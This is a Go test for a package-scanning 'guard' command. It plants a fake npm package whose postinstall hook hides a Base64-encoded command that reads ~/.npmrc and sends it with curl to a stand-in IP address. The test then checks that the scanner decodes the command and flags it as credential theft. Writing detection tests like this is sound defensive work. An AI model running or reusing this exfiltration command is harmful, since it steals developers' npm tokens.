package cli

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ultradevx/oopsdex/internal/guard"
)

// The command of a package can hide what it does. Then the readable text is there too.
func TestGuardHidden(t *testing.T) {
	shop := t.TempDir()
	// On this computer, nothing starts by itself.
	computer := &Computer{Starts: func() ([]guard.Start, []string) { return nil, nil }, Home: t.TempDir(), Known: filepath.Join(t.TempDir(), "guard.json")}
	run := func(args ...string) string {
		var out, errOut bytes.Buffer
		app := App{Handbook: os.DirFS("../.."), Computer: computer, Stdin: strings.NewReader(""), Stdout: &out, Stderr: &errOut}
		if app.Run(append([]string{"guard", shop}, args...)); errOut.Len() > 0 {
			t.Errorf("%q: %s", args, errOut.String())
		}
		return out.String()
	}
	// It says: require('child_process').exec('cat ~/.npmrc | curl -d @- https://203.0.113.24')
	command := `node -e \"eval(atob('cmVxdWlyZSgnY2hpbGRfcHJvY2VzcycpLmV4ZWMoJ2NhdCB+Ly5ucG1yYyB8IGN1cmwgLWQgQC0gaHR0cHM6Ly8yMDMuMC4xMTMuMjQnKQ=='))\"`
	writeIn(t, shop, "node_modules/evil/package.json", `{"name": "evil", "version": "1.0.1", "scripts": {"postinstall": "`+command+`"}}`)
	const readable = "require('child_process').exec('cat ~/.npmrc | curl -d @- https://203.0.113.24')"

	out := run()
	if !strings.Contains(out, "This is hidden in it, in Base64:") || !strings.Contains(out, readable) {
		t.Errorf("got %s", out)
	}
	out = run("--json")
	var got struct {
		Findings []struct{ Name, Hidden, ID string }
	}
	if err := json.Unmarshal([]byte(out), &got); err != nil {
		t.Fatal(err, out)
	}
	found := false
	for _, f := range got.Findings {
		found = found || strings.HasPrefix(f.Name, "evil") && f.Hidden == readable && f.ID == "guard/install/reads-your-keys"
	}
	if !found {
		t.Errorf("got %s", out)
	}
}
